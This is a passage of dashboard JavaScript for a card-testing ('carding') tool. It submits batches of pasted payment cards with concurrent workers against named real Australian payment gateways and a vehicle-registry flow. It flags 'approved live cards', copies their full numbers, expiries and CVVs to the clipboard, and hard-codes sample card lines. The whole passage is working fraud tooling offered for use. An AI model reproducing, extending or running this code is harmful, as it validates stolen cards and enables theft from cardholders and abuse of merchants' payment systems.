                if (checkoutTotal) checkoutTotal.textContent = checkoutResults.length + ' results';
                if (checkoutRemaining) checkoutRemaining.textContent = (checkoutRes.remaining_plates || 0) + ' in queue';
                if (checkoutResults.length === 0) {
                    checkoutBody.innerHTML = '<tr><td colspan="5" style="text-align:center; padding:20px; color:var(--text-muted);">No checkout results.</td></tr>';
                } else {
                    const recent = checkoutResults.slice(-20).reverse();
                    checkoutBody.innerHTML = recent.map(r => {
                        const status = r.status || '—';
                        const statusColor = status === 'SUCCESS'
                            ? 'color:var(--accent-success); font-weight:600;'
                            : status === 'FAILED' || status === 'SUBMIT_NOT_CONFIRMED'
                            ? 'color:#ff5e62;'
                            : 'color:var(--text-muted);';
                        const cardDisplay = r.card_last4 ? `****${r.card_last4}` : '—';
                        let timeStr = '—';
                        try {
                            const d = new Date(r.timestamp);
                            if (!isNaN(d.getTime())) timeStr = d.toLocaleTimeString();
                        } catch {}
                        const retestBtn = buildCheckoutRetestButton(r);
                        return `<tr style="border-bottom:1px solid rgba(255,255,255,0.03);">
                            <td style="padding:6px 14px; color:var(--accent-primary);">${r.plate || '—'}</td>
                            <td style="padding:6px 14px; ${statusColor}">${status}</td>
                            <td style="padding:6px 14px; color:var(--text-secondary);">${cardDisplay}</td>
                            <td style="padding:6px 14px; color:var(--text-muted); font-size:0.75rem;">${timeStr}</td>
                            <td style="padding:6px 14px; white-space:nowrap;">${retestBtn || '—'}</td>
                        </tr>`;
                    }).join('');
                    bindCheckoutRetestButtons(checkoutBody);
                }
            }

        } catch (err) {
            console.error('Dashboard poll error:', err);
        }
    }

    // CSV refresh button
    const csvRefreshBtn = document.getElementById('dash-csv-refresh');
    if (csvRefreshBtn) {
        csvRefreshBtn.onclick = () => pollDashboard();
    }

    // Start/stop dashboard polling based on navigation
    const origNavigateTo = navigateTo;
    navigateTo = function(target) {
        origNavigateTo(target);
        if (target === 'mod-dashboard') {
            pollDashboard();
            if (!dashPoll) dashPoll = setInterval(pollDashboard, 5000);
        } else {
            if (dashPoll) { clearInterval(dashPoll); dashPoll = null; }
        }
    };

    // ═══════════════════════════════════════════════════════════════════════════
    // FULL PAYMENT FLOW (scan → checkout → bridge → bpoint → ppsr)
    // ═══════════════════════════════════════════════════════════════════════════

    let flowPoll = null;
    const FLOW_STAGE_ORDER = ['scan', 'checkout', 'bridge', 'bpoint', 'ppsr', 'complete'];

    function collectFlowConfigFromUi() {
        return {
            stages: {
                scan: !!document.getElementById('flow-stage-scan')?.checked,
                checkout: !!document.getElementById('flow-stage-checkout')?.checked,
                bpoint: !!document.getElementById('flow-stage-bpoint')?.checked,
                ppsr: !!document.getElementById('flow-stage-ppsr')?.checked,
            },
            term: parseInt(document.getElementById('flow-term')?.value || '12', 10),
            headless: !!document.getElementById('flow-headless')?.checked,
            regoWorkers: parseInt(document.getElementById('flow-workers')?.value || '3', 10),
            maxHits: parseInt(document.getElementById('flow-max-hits')?.value || '3', 10),
            startPlate: (document.getElementById('flow-start-plate')?.value || '').trim() || null,
            plates: document.getElementById('flow-plates')?.value || '',
            cards: document.getElementById('flow-cards')?.value || '',
        };
    }

    function applyFlowConfigToUi(cfg) {
        if (!cfg) return;
        const s = cfg.stages || {};
        const setChk = (id, v) => { const el = document.getElementById(id); if (el) el.checked = !!v; };
        setChk('flow-stage-scan', s.scan !== false);
        setChk('flow-stage-checkout', s.checkout !== false);
        setChk('flow-stage-bpoint', s.bpoint !== false);
        setChk('flow-stage-ppsr', s.ppsr !== false);
        const term = document.getElementById('flow-term');
        if (term && cfg.term) term.value = String(cfg.term);
        const workers = document.getElementById('flow-workers');
        if (workers && cfg.regoWorkers != null) workers.value = String(cfg.regoWorkers);
        const maxHits = document.getElementById('flow-max-hits');
        if (maxHits && cfg.maxHits != null) maxHits.value = String(cfg.maxHits);
        const headless = document.getElementById('flow-headless');
        if (headless && cfg.headless != null) headless.checked = !!cfg.headless;
        const startPlate = document.getElementById('flow-start-plate');
        if (startPlate && cfg.startPlate) startPlate.value = cfg.startPlate;
    }

    function renderPaymentFlowStatus(st) {
        if (!st) return;
        const c = st.counts || {};
        const setTxt = (id, v) => { const el = document.getElementById(id); if (el) el.textContent = v; };
        setTxt('flow-count-hits', c.rego_hits ?? 0);
        setTxt('flow-count-queue', c.plates_queued ?? 0);
        setTxt('flow-count-ok', c.checkout_success ?? 0);
        setTxt('flow-count-fail', c.checkout_failed ?? 0);
        setTxt('flow-count-vault', c.vault_cards ?? 0);
        setTxt('flow-count-ppsr', c.ppsr_dead_cards ?? 0);
        setTxt('flow-message', st.message || '—');
        setTxt('flow-stage-label', `stage: ${st.stage || 'idle'}${st.running ? ' · running' : ''}`);

        const activeIdx = FLOW_STAGE_ORDER.indexOf(st.stage);
        document.querySelectorAll('.flow-stage-chip').forEach((chip) => {
            const stage = chip.getAttribute('data-stage');
            chip.classList.remove('is-active', 'is-done', 'is-error');
            const idx = FLOW_STAGE_ORDER.indexOf(stage);
            if (st.stage === 'error' && stage === 'complete') {
                chip.classList.add('is-error');
            } else if (st.stage === stage) {
                chip.classList.add(st.stage === 'error' || st.stage === 'stopped' ? 'is-error' : 'is-active');
            } else if (activeIdx >= 0 && idx >= 0 && idx < activeIdx) {
                chip.classList.add('is-done');
            } else if (st.stage === 'complete' && stage !== 'complete') {
                chip.classList.add('is-done');
            } else if (st.stage === 'complete' && stage === 'complete') {
                chip.classList.add('is-done');
            }
        });

        const startBtn = document.getElementById('btn-flow-start');
        const stopBtn = document.getElementById('btn-flow-stop');
        if (startBtn) startBtn.disabled = !!st.running;
        if (stopBtn) stopBtn.disabled = !st.running;

        const logsEl = document.getElementById('flow-logs-body');
        if (logsEl && Array.isArray(st.logs)) {
            if (st.logs.length === 0) {
                logsEl.innerHTML = '<div class="table-empty">No flow activity yet.</div>';
            } else {
                logsEl.innerHTML = st.logs.map((line) => {
                    const esc = String(line).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
                    return `<div>${esc}</div>`;
                }).join('');
                logsEl.scrollTop = logsEl.scrollHeight;
            }
        }
    }

    async function pollPaymentFlow() {
        try {
            const res = await fetch('/api/payment-flow/status');
            if (!res.ok) return;
            const st = await res.json();
            renderPaymentFlowStatus(st);
        } catch (e) {
            console.warn('payment-flow poll failed', e);
        }
    }

    // Load saved config once
    fetch('/api/payment-flow/config').then(r => r.ok ? r.json() : null).then(cfg => {
        if (cfg) applyFlowConfigToUi(cfg);
    }).catch(() => {});

    const btnFlowStart = document.getElementById('btn-flow-start');
    if (btnFlowStart) {
        btnFlowStart.addEventListener('click', async () => {
            hapticHeavy();
            const body = collectFlowConfigFromUi();
            btnFlowStart.disabled = true;
            try {
                const res = await fetch('/api/payment-flow/start', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(body),
                });
                const data = await res.json();
                renderPaymentFlowStatus(data);
                if (!res.ok || data.success === false) {
                    showToast(data.last_error || data.message || 'Failed to start flow', '⚠️');
                } else {
                    showToast('Full payment flow started', '🔗');
                    if (!flowPoll) flowPoll = setInterval(pollPaymentFlow, 2500);
                }
            } catch (e) {
                showToast('Start failed: ' + (e.message || e), '❌');
            } finally {
                btnFlowStart.disabled = false;
            }
        });
    }

    const btnFlowStop = document.getElementById('btn-flow-stop');
    if (btnFlowStop) {
        btnFlowStop.addEventListener('click', async () => {
            haptic();
            try {
                const res = await fetch('/api/payment-flow/stop', { method: 'POST' });
                const data = await res.json();
                renderPaymentFlowStatus(data);
                showToast('Flow stopped', '⏹');
            } catch (e) {
                showToast('Stop failed', '❌');
            }
        });
    }

    const flowPlatesInput = document.getElementById('flow-plates');
    if (flowPlatesInput) {
        flowPlatesInput.addEventListener('paste', (e) => {
            const pasted = (e.clipboardData || window.clipboardData)?.getData('text') || '';
            const plates = extractPlatesFromText(pasted);
            if (plates.length > 0) {
                e.preventDefault();
                const existing = extractPlatesFromText(flowPlatesInput.value);
                const combined = [...new Set([...existing, ...plates])];
                flowPlatesInput.value = combined.join('\n');
                showToast(`Extracted ${plates.length} flow plate(s) (total ${combined.length})`, '🚗', 2000);
            }
        });
    }

    const flowCardsInput = document.getElementById('flow-cards');
    if (flowCardsInput) {
        flowCardsInput.addEventListener('paste', () => {
            setTimeout(() => {
                const cards = extractCardsFromText(flowCardsInput.value);
                if (cards.length > 0) {
                    flowCardsInput.value = cards.map(c => `${c.cardholder_name}|${c.card_number}|${c.expiry_month}|${c.expiry_year}|${c.cvv}`).join('\n');
                    showToast(`Extracted ${cards.length} flow card(s)`, '💳', 2000);
                }
            }, 0);
        });
    }

    const flowStartPlateInput = document.getElementById('flow-start-plate');
    if (flowStartPlateInput) {
        flowStartPlateInput.addEventListener('paste', (e) => {
            const pasted = (e.clipboardData || window.clipboardData)?.getData('text') || '';
            const plates = extractPlatesFromText(pasted);
            if (plates.length > 0) {
                e.preventDefault();
                flowStartPlateInput.value = plates[0];
                showToast(`Extracted flow start plate ${plates[0]}`, '🚗', 1500);
            }
        });
    }

    // ═══════════════════════════════════════════════════════════════════════════
    // TOP 5 DIRECT CHECKOUTS CONTROLLER
    // ═══════════════════════════════════════════════════════════════════════════

    let directSelectedTarget = 'all';
    let directIsRunning = false;
    let directShouldStop = false;
    let directExecutionResults = [];

    const directCardsInput = document.getElementById('direct-cards-input');
    const directQueueCount = document.getElementById('direct-queue-count');
    const directConcurrencySelect = document.getElementById('direct-concurrency');
    const btnDirectSampleCards = document.getElementById('btn-direct-sample-cards');
    const btnDirectClearQueue = document.getElementById('btn-direct-clear-queue');
    const btnDirectStart = document.getElementById('btn-direct-start');
    const btnDirectStop = document.getElementById('btn-direct-stop');
    const directResultsBody = document.getElementById('direct-results-body');
    const btnDirectClearResults = document.getElementById('btn-direct-clear-results');
    const btnDirectExportCsv = document.getElementById('btn-direct-export-csv');
    const btnDirectCopyApproved = document.getElementById('btn-direct-copy-approved');
    const directStatProcessed = document.getElementById('direct-stat-processed');
    const directStatApproved = document.getElementById('direct-stat-approved');
    const directStatDeclined = document.getElementById('direct-stat-declined');
    const directStatPercent = document.getElementById('direct-stat-percent');
    const directProgressBar = document.getElementById('direct-progress-bar');

    // Target Selection Cards
    const directTargetCards = document.querySelectorAll('.target-card[data-direct-target]');
    directTargetCards.forEach(card => {
        card.addEventListener('click', () => {
            directTargetCards.forEach(c => c.classList.remove('active'));
            card.classList.add('active');
            directSelectedTarget = card.dataset.directTarget;
            haptic();
            showToast(`Selected Gateway: ${card.querySelector('.target-title')?.textContent || directSelectedTarget}`, '🎯', 1500);
        });
    });

    // Parse cards from textarea and update queue counter
    function parseDirectCardsQueue() {
        if (!directCardsInput) return [];
        const lines = directCardsInput.value.split('\n').map(l => l.trim()).filter(Boolean);
        const cards = [];
        for (const line of lines) {
            const extracted = extractCardFromLine(line);
            if (extracted && extracted.card_number) {
                cards.push(extracted);
            }
        }
        if (directQueueCount) {
            directQueueCount.textContent = `${cards.length} card${cards.length === 1 ? '' : 's'} queued`;
        }
        return cards;
    }

    if (directCardsInput) {
        directCardsInput.addEventListener('input', () => {
            parseDirectCardsQueue();
        });
        directCardsInput.addEventListener('paste', () => {
            setTimeout(parseDirectCardsQueue, 50);
        });
    }

    // Sample cards insertion
    if (btnDirectSampleCards && directCardsInput) {
        btnDirectSampleCards.addEventListener('click', () => {
            const sample = [
                'John Smith|4564790011995921|03|27|157',
                'Sarah Connor 5425 2334 3010 9903 12/28 123',
                '4622630014363240:01:28:429',
                'Bruce Wayne|4072201024371618|03|27|599',
                'Diana Prince|5192440104205518|04|28|064'
            ].join('\n');
            directCardsInput.value = sample;
            parseDirectCardsQueue();
            haptic();
            showToast('Loaded 5 multi-format sample cards', '📋', 2000);
        });
    }

    if (btnDirectClearQueue && directCardsInput) {
        btnDirectClearQueue.addEventListener('click', () => {
            directCardsInput.value = '';
            parseDirectCardsQueue();
            haptic();
        });
    }

    if (btnDirectClearResults && directResultsBody) {
        btnDirectClearResults.addEventListener('click', () => {
            directExecutionResults = [];
            directResultsBody.innerHTML = '<tr><td colspan="7" class="table-empty">Table cleared. Paste cards above and click "Run Checks".</td></tr>';
            if (directStatProcessed) directStatProcessed.textContent = '0';
            if (directStatApproved) directStatApproved.textContent = '0';
            if (directStatDeclined) directStatDeclined.textContent = '0';
            if (directStatPercent) directStatPercent.textContent = '0%';
            if (directProgressBar) directProgressBar.style.width = '0%';
            haptic();
        });
    }

    // Export CSV
    if (btnDirectExportCsv) {
        btnDirectExportCsv.addEventListener('click', () => {
            if (directExecutionResults.length === 0) {
                showToast('No execution results to export', '⚠️', 2000);
                return;
            }
            const headers = ['Timestamp', 'Target', 'Card_Masked', 'Expiry_Month', 'Expiry_Year', 'Outcome', 'Details', 'Duration', 'Screenshot'];
            const rows = directExecutionResults.map(r => [
                `"${r.timestamp || ''}"`,
                `"${r.target_name || r.target || ''}"`,
                `"${r.card_number_masked || ''}"`,
                `"${r.expiry_month || ''}"`,
                `"${r.expiry_year || ''}"`,
                `"${r.outcome || ''}"`,
                `"${(r.details || '').replace(/"/g, '""')}"`,
                `"${r.duration || ''}"`,
                `"${r.screenshot || ''}"`
            ]);
            const csv = [headers.join(','), ...rows.map(r => r.join(','))].join('\n');
            const blob = new Blob([csv], { type: 'text/csv' });
            const url = URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.href = url;
            a.download = `direct_checkouts_${Date.now()}.csv`;
            a.click();
            URL.revokeObjectURL(url);
            showToast(`Exported ${directExecutionResults.length} records to CSV`, '📥', 2500);
        });
    }

    // Copy Approved Live Cards
    if (btnDirectCopyApproved) {
        btnDirectCopyApproved.addEventListener('click', () => {
            const approved = directExecutionResults.filter(r => r.outcome === 'APPROVED' && r.raw_card);
            if (approved.length === 0) {
                showToast('No approved live cards in current session', '⚠️', 2000);
                return;
            }
            const text = approved.map(r => `${r.raw_card.card_number}|${r.raw_card.expiry_month}|${r.raw_card.expiry_year}|${r.raw_card.cvv || ''}`).join('\n');
            navigator.clipboard?.writeText(text).then(() => {
                hapticHeavy();
                showToast(`Copied ${approved.length} approved cards to clipboard!`, '📋', 2500);
            }).catch(() => {
                showToast('Clipboard access denied', '❌', 2000);
            });
        });
    }

    // Batch Execution Runner (zero-lookup gateways prioritized)
    const TARGET_ROTATION_POOL = ['tricare', 'stjohn', 'commbank', 'restoration', 'wa_dot'];
    let targetRotationIndex = 0;

    async function runDirectCardCheck(card, targetId) {
        try {
            const res = await fetch('/api/direct-checkout/test-card', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    target: targetId,
                    card,
                    headless: true,
                }),
            });

            if (!res.ok) {
                const errJson = await res.json().catch(() => ({}));
                let errorMsg = errJson.details || errJson.error;
                if (!errorMsg) {
                    if (res.status === 404) {
                        errorMsg = 'Server restart needed (restart npm run dev in terminal)';
                    } else if (res.status === 401) {
                        errorMsg = 'Session expired — please refresh and log in';
                    } else if (res.status === 504) {
                        errorMsg = 'Gateway timed out (45s)';
                    } else {
                        errorMsg = `Server error (HTTP ${res.status})`;
                    }
                }
                return {
                    success: false,
                    outcome: 'ERROR',
                    target: targetId,
                    target_name: targetId,
                    card_last4: card.card_number.slice(-4),
                    card_number_masked: `•••• ${card.card_number.slice(-4)}`,
                    details: errorMsg,
                    duration: '—',
                };
            }

            const data = await res.json();
            return data;
        } catch (err) {
            return {
                success: false,
                outcome: 'ERROR',
                target: targetId,
                target_name: targetId,
                card_last4: card.card_number.slice(-4),
                card_number_masked: `•••• ${card.card_number.slice(-4)}`,
                details: err.message || 'Network error',
                duration: '—',
            };
        }
    }

    if (btnDirectStart) {
        btnDirectStart.addEventListener('click', async () => {
            const cards = parseDirectCardsQueue();
            if (cards.length === 0) {
                showToast('Please enter at least one valid card', '⚠️', 2500);
                return;
            }

            directIsRunning = true;
            directShouldStop = false;
            btnDirectStart.disabled = true;
            if (btnDirectStop) btnDirectStop.disabled = false;

            const concurrency = Math.max(1, parseInt(directConcurrencySelect?.value || '2', 10));
            const totalCards = cards.length;
            let processedCount = 0;
            let approvedCount = 0;
            let declinedCount = 0;

            if (directResultsBody && directExecutionResults.length === 0) {
                directResultsBody.innerHTML = '';
            }

            showToast(`Starting Direct Checkouts (${totalCards} cards, ${concurrency} workers)`, '🚀', 2000);

            // Concurrency worker pool
            let nextIndex = 0;
            const workerPool = Array.from({ length: concurrency }, async () => {
                while (nextIndex < cards.length) {
                    if (directShouldStop) break;
                    const currentIndex = nextIndex++;
                    const card = cards[currentIndex];

                    // Resolve target
                    let targetId = directSelectedTarget;
                    if (targetId === 'all') {
                        targetId = TARGET_ROTATION_POOL[targetRotationIndex % TARGET_ROTATION_POOL.length];
                        targetRotationIndex++;
                    }

                    // Create placeholder row in table
                    const l4 = card.card_number.slice(-4);
                    const row = document.createElement('tr');
                    row.style.transition = 'all 0.3s ease';
                    row.innerHTML = `
                        <td><span style="font-weight:600; color:var(--cyan);">${targetId.toUpperCase()}</span></td>
                        <td><code>•••• ${l4}</code></td>
                        <td>${card.expiry_month}/${card.expiry_year}</td>
                        <td><span class="status-badge status-pending" style="display:inline-flex; align-items:center; gap:4px; padding:3px 8px; font-size:0.75rem; border-radius:999px; background:rgba(56, 189, 248, 0.15); color:#38bdf8;"><span class="pulse-dot" style="background:#38bdf8; width:6px; height:6px;"></span> Processing</span></td>
                        <td style="color:var(--text-muted); font-size:0.8rem;">Submitting to payment gateway…</td>
                        <td><span style="font-size:0.78rem; color:var(--text-muted);">—</span></td>
                        <td>—</td>
                    `;
                    if (directResultsBody) {
                        directResultsBody.prepend(row);
                    }

                    // Execute check
                    const result = await runDirectCardCheck(card, targetId);

                    // Attach raw credentials to in-memory result for clipboard copy
                    result.raw_card = card;
                    result.expiry_month = card.expiry_month;
                    result.expiry_year = card.expiry_year;
                    directExecutionResults.unshift(result);

                    processedCount++;
                    if (result.outcome === 'APPROVED') {
                        approvedCount++;
                        hapticHeavy();
                        showToast(`CARD APPROVED! ****${l4} on ${result.target_name}`, '💎', 3500);
                    } else if (result.outcome === 'DECLINED') {
                        declinedCount++;
                    }

                    // Update UI Row
                    const isApproved = result.outcome === 'APPROVED';
                    const isDeclined = result.outcome === 'DECLINED';
                    const badgeBg = isApproved ? 'rgba(16, 185, 129, 0.2)' : isDeclined ? 'rgba(244, 63, 94, 0.18)' : 'rgba(245, 158, 11, 0.18)';
                    const badgeColor = isApproved ? '#10b981' : isDeclined ? '#f43f5e' : '#f59e0b';
                    const rowHighlight = isApproved ? 'rgba(16, 185, 129, 0.08)' : '';

                    if (rowHighlight) row.style.background = rowHighlight;
                    const shotLink = result.screenshot ? `<a href="${result.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;display:inline-block;padding:0 5px;" title="View Screenshot">📸</a>` : '—';

                    row.innerHTML = `
                        <td><span style="font-weight:600; color:var(--text-primary);">${result.target_name || targetId}</span></td>
                        <td><code>•••• ${l4}</code></td>
                        <td>${card.expiry_month}/${card.expiry_year}</td>
                        <td><span class="status-badge" style="display:inline-block; padding:3px 10px; font-weight:700; font-size:0.75rem; border-radius:999px; background:${badgeBg}; color:${badgeColor}; border:1px solid ${badgeColor}40;">${result.outcome}</span></td>
                        <td style="color:${isApproved ? '#10b981' : 'var(--text-secondary)'}; font-size:0.8rem; max-width:280px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap;" title="${result.details || ''}">${result.details || '—'}</td>
                        <td><span style="font-size:0.78rem; font-family:var(--font-mono); color:var(--text-muted);">${result.duration || '—'}</span></td>
                        <td style="text-align:center;">${shotLink}</td>
                    `;

                    // Update metrics
                    if (directStatProcessed) directStatProcessed.textContent = String(processedCount);
                    if (directStatApproved) directStatApproved.textContent = String(approvedCount);
                    if (directStatDeclined) directStatDeclined.textContent = String(declinedCount);
                    const pct = Math.round((processedCount / totalCards) * 100);
                    if (directStatPercent) directStatPercent.textContent = `${pct}%`;
                    if (directProgressBar) directProgressBar.style.width = `${pct}%`;
                }
            });

            await Promise.all(workerPool);

            directIsRunning = false;
            btnDirectStart.disabled = false;
            if (btnDirectStop) btnDirectStop.disabled = true;

            if (directShouldStop) {
                showToast(`Run stopped by user (${processedCount}/${totalCards} completed)`, '⏹', 2500);
            } else {
                showToast(`Batch complete: ${approvedCount} approved, ${declinedCount} declined`, '🏁', 3000);
            }
        });
    }

    if (btnDirectStop) {
        btnDirectStop.addEventListener('click', () => {
            if (directIsRunning) {
                directShouldStop = true;
                btnDirectStop.disabled = true;
                showToast('Stopping worker pool...', '⏳', 1500);
            }
        });
    }

    document.addEventListener('visibilitychange', () => {
        if (document.hidden) {
            if (checkoutPoll) { clearInterval(checkoutPoll); checkoutPoll = null; }
            if (regoPoll) { clearInterval(regoPoll); regoPoll = null; }
            if (bpointPoll) { clearInterval(bpointPoll); bpointPoll = null; }
            if (flowPoll) { clearInterval(flowPoll); flowPoll = null; }
            if (dashPoll) { clearInterval(dashPoll); dashPoll = null; }
            if (syslogsInterval) { clearInterval(syslogsInterval); syslogsInterval = null; }
            return;
        }
        const active = document.querySelector('.module-view.active');
        if (active) navigateTo(active.id);
    });

    if (typeof checkPpsrMaintenance === 'function') {
        checkPpsrMaintenance();
    }
});
